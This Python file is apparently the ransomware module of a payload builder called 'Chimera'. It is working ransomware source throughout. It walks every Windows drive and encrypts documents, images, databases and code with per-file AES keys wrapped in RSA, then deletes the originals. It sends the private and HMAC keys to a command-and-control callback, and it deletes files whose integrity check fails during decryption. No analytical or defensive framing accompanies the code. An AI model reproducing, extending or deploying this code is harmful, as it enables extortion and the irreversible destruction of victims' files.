# ~/Desktop/Chimera/PayloadBuilder/modules/ransomware.py
"""
Ransomware Engine Module - Chimera
===================================
- Unique RSA-2048 key pair per victim
- Per-file AES-256-CBC encryption with random IV
- RSA encryption of AES keys (multi-layer)
- HMAC-SHA256 integrity tag to prevent tampering
- Automatic file deletion on integrity failure (anti-decryption)
- Sends private key and HMAC keys to C2 server; no keys remain on victim
"""
import os
import time
import struct
import base64
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES, PKCS1_OAEP
from Crypto.Hash import SHA256, HMAC
from Crypto.Random import get_random_bytes
from Crypto.Util.Padding import pad, unpad

class RansomwareEngine:
    def __init__(self, send_key_callback=None):
        self.public_key = None
        self.private_key = None
        self.encrypted_files = []
        self.hmac_keys = {}
        self.target_extensions = [
            '.txt', '.docx', '.xlsx', '.pdf', '.jpg', '.jpeg', '.png',
            '.gif', '.bmp', '.tiff', '.psd', '.ai', '.svg',
            '.zip', '.rar', '.7z', '.mp3', '.mp4', '.avi', '.mov',
            '.ppt', '.pptx', '.odt', '.ods', '.odp', '.csv',
            '.doc', '.xls', '.ppt', '.xml', '.json', '.log',
            '.db', '.sqlite', '.bak', '.backup', '.php', '.html',
            '.py', '.js', '.css', '.c', '.cpp', '.java', '.go',
        ]
        self.send_to_c2 = send_key_callback or (lambda data: None)

    def generate_keys(self):
        try:
            self.rsa_key = RSA.generate(2048)
            self.private_key = self.rsa_key.export_key()
            self.public_key = self.rsa_key.publickey().export_key()
            self._send_private_key()
            self.rsa_key = None
            self.private_key = None
            return {
                "rsa_public": base64.b64encode(self.public_key).decode('utf-8')
            }
        except Exception as e:
            print(f"[RANSOM] Key generation error: {e}")
            return None

    def _send_private_key(self):
        if self.private_key:
            data = {
                "type": "ransomware_keys",
                "content": {
                    "private_key": base64.b64encode(self.private_key).decode('utf-8'),
                    "hmac_keys": {}
                }
            }
            self.send_to_c2(data)

    def _send_hmac_key(self, filepath, hmac_key):
        real_path = os.path.realpath(filepath)
        self.hmac_keys[real_path] = hmac_key
        data = {
            "type": "hmac_key",
            "content": {
                "file": real_path,
                "hmac_key": base64.b64encode(hmac_key).decode('utf-8')
            }
        }
        self.send_to_c2(data)

    def encrypt_specific_file(self, filepath):
        try:
            if not os.path.exists(filepath) or os.path.isdir(filepath):
                return {"status": "error", "message": "Invalid file"}
            if not os.access(filepath, os.R_OK) or not os.access(os.path.dirname(filepath), os.W_OK):
                return {"status": "error", "message": "Permission denied"}
            file_aes_key = get_random_bytes(32)
            with open(filepath, 'rb') as f:
                plaintext = f.read()
            iv = get_random_bytes(16)
            cipher = AES.new(file_aes_key, AES.MODE_CBC, iv)
            ciphertext = cipher.encrypt(pad(plaintext, AES.block_size))
            rsa_cipher = PKCS1_OAEP.new(RSA.import_key(self.public_key))
            encrypted_aes_key = rsa_cipher.encrypt(file_aes_key)
            hmac_key = get_random_bytes(32)
            h = HMAC.new(hmac_key, digestmod=SHA256)
            h.update(encrypted_aes_key + ciphertext)
            signature = h.digest()
            header = iv + struct.pack('<H', len(encrypted_aes_key)) + encrypted_aes_key
            final_data = header + ciphertext + signature
            enc_path = filepath + '.encrypted'
            with open(enc_path, 'wb') as f:
                f.write(final_data)
            os.remove(filepath)
            self.encrypted_files.append(enc_path)
            self._send_hmac_key(enc_path, hmac_key)
            return {"status": "success", "file": filepath, "encrypted": enc_path}
        except Exception as e:
            return {"status": "error", "message": str(e)}

    def encrypt_full_system(self):
        drives = [f"{d}:\\" for d in 'CDEFGHIJKLMNOPQRSTUVWXYZ' if os.path.exists(f"{d}:\\")]
        exclude = ['Windows', 'Program Files', 'Program Files (x86)', 'System32', 'Temp', 'boot']
        results = []
        total = 0
        for drive in drives:
            for root, dirs, files in os.walk(drive, topdown=True):
                dirs[:] = [d for d in dirs if d not in exclude]
                for file in files:
                    ext = os.path.splitext(file)[1].lower()
                    if ext not in self.target_extensions or file.endswith('.encrypted'):
                        continue
                    full = os.path.join(root, file)
                    r = self.encrypt_specific_file(full)
                    results.append(r)
                    if r.get('status') == 'success':
                        total += 1
                    time.sleep(0.05)
        return {"status": "success", "files_encrypted": total, "details": results}

    def encrypt_directory(self, dirpath):
        if not os.path.exists(dirpath):
            return {"status": "error", "message": "Directory not found"}
        results = []
        for root, _, files in os.walk(dirpath):
            for file in files:
                ext = os.path.splitext(file)[1].lower()
                if ext in self.target_extensions and not file.endswith('.encrypted'):
                    full = os.path.join(root, file)
                    r = self.encrypt_specific_file(full)
                    results.append(r)
                    time.sleep(0.02)
        return {"status": "success", "files_encrypted": len(self.encrypted_files), "details": results}

    @staticmethod
    def safe_decrypt_file(encrypted_path, private_key_pem, hmac_key, log_callback=None):
        def log(msg):
            if log_callback:
                log_callback(msg)
            else:
                print(msg)
        try:
            with open(encrypted_path, 'rb') as f:
                data = f.read()
            iv = data[:16]
            aes_key_len = struct.unpack('<H', data[16:18])[0]
            encrypted_aes_key = data[18:18 + aes_key_len]
            offset = 18 + aes_key_len
            signature = data[-32:]
            ciphertext = data[offset:-32]
            h = HMAC.new(hmac_key, digestmod=SHA256)
            h.update(encrypted_aes_key + ciphertext)
            try:
                h.verify(signature)
            except ValueError:
                log(f"❌ HMAC verification failed for {encrypted_path}")
                if os.path.exists(encrypted_path):
                    os.remove(encrypted_path)
                raise Exception("Integrity check failed – file deleted.")
            rsa_cipher = PKCS1_OAEP.new(RSA.import_key(private_key_pem))
            file_aes_key = rsa_cipher.decrypt(encrypted_aes_key)
            cipher = AES.new(file_aes_key, AES.MODE_CBC, iv)
            plaintext = unpad(cipher.decrypt(ciphertext), AES.block_size)
            original_path = encrypted_path.replace('.encrypted', '')
            with open(original_path, 'wb') as f:
                f.write(plaintext)
            os.remove(encrypted_path)
            log(f"✅ Decrypted: {original_path}")
            return True
        except Exception as e:
            log(f"❌ Error decrypting {encrypted_path}: {e}")
            raise e
